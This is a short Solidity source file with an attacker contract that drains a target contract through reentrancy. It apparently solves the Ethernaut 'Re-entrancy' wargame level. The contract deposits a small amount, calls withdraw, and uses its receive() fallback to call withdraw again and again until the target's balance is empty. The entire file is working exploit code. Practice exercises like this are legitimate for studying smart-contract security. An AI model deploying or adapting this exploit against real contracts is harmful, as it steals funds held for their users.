// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Reentrance {
    function donate(address _to) external payable;
    function withdraw(uint256 _amount) external;
}

contract Re{

    Reentrance public victim;

    constructor(address target) payable {
        victim = Reentrance(target);
    }

    function SendMoney() public {
        victim.donate{value: 0.001 ether}(address(this));
    }

    function With() public {
        victim.withdraw(1000000000000000);
    }

    receive() external payable {
        if (address(victim).balance >= 1000000000000000) {
            victim.withdraw(1000000000000000);
        }
    }
}
